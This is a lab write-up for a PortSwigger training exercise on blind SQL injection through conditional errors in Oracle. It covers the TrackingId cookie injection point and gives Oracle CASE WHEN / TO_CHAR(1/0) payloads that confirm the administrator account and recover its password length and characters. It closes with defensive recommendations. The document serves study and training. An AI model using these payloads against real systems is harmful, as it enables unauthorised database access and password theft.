# Blind SQL Injection — Conditional Errors

## 1. Lab Overview

- **Category:** Blind SQL Injection
- **Technique:** Conditional Errors
- **Platform:** PortSwigger Web Security Academy
- **Database:** Oracle
- **Injection Point:** `TrackingId` cookie
- **Tool:** Burp Suite Repeater
- **Status:** Completed

## 2. Objective

The objective was to identify a blind SQL injection vulnerability by triggering database errors when specific SQL conditions were true.

Unlike conditional-response testing, this technique uses database errors as an indirect signal to determine whether a condition is true or false.

## 3. Testing Methodology

1. Opened the PortSwigger lab in a browser.
2. Intercepted the HTTP request using Burp Suite.
3. Located the `TrackingId` cookie.
4. Sent the request to Burp Suite Repeater.
5. Modified the cookie value to test SQL expressions.
6. Compared normal responses with database error responses.
7. Used conditional SQL logic to investigate the administrator account.

## 4. Payloads

**Basic Oracle query test**

```sql
xyz'||(SELECT '' FROM dual)||'
```

This tests whether a subquery can be executed in the injected SQL expression.

**Condition that triggers an error**

```sql
xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

**Condition that does not trigger an error**

```sql
xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

## 5. Understanding the Payload

- `xyz` represents the original cookie value.
- `'` closes the original string.
- `||` concatenates SQL expressions in Oracle.
- `SELECT` executes a database query.
- `CASE WHEN` evaluates a condition.
- `1=1` is true; `1=2` is false.
- `TO_CHAR(1/0)` attempts division by zero and triggers a database error.
- `ELSE ''` returns an empty string when the condition is false.
- `FROM dual` uses Oracle's built-in one-row table.

## 6. Checking the Administrator Account

A conditional error can also test whether a particular database record exists.

```sql
xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

If the administrator record exists and the condition is true, the expression can trigger an error.

## 7. Password Length Testing

The following expression tests whether the administrator's password is longer than one character:

```sql
xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

By changing the number, the password length can be determined through the error response.

## 8. Character Extraction

The following expression checks whether the first password character is `a`:

```sql
xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

The character position and tested character can be changed to investigate the password one character at a time.

## 9. Observations

- Conditional SQL expressions produced different results depending on whether the condition was true or false.
- A division-by-zero expression could trigger a database error.
- Error responses provided an indirect way to test database conditions.
- The technique could be used to investigate account data without displaying the data directly.

## 10. Result

The conditional-error technique was used to investigate database conditions in the authorised PortSwigger training lab.

## 11. Key Learning

- Understanding blind SQL injection through conditional errors.
- Recognising Oracle SQL concatenation and the `DUAL` table.
- Using `CASE WHEN` to control database behaviour.
- Using database errors as an indirect information channel.
- Testing account information and password characteristics.

## 12. Security Recommendations

- Use parameterized queries and prepared statements.
- Never build SQL queries by directly concatenating untrusted input.
- Avoid exposing detailed database errors to users.
- Log database errors securely on the server.

---

**Practice Environment:** PortSwigger Web Security Academy.

All testing was performed in an authorised training environment.

*Note: These payloads document the reconstructed lab technique. The exact character-testing method and final extracted password should only be added if confirmed from your own lab work.*
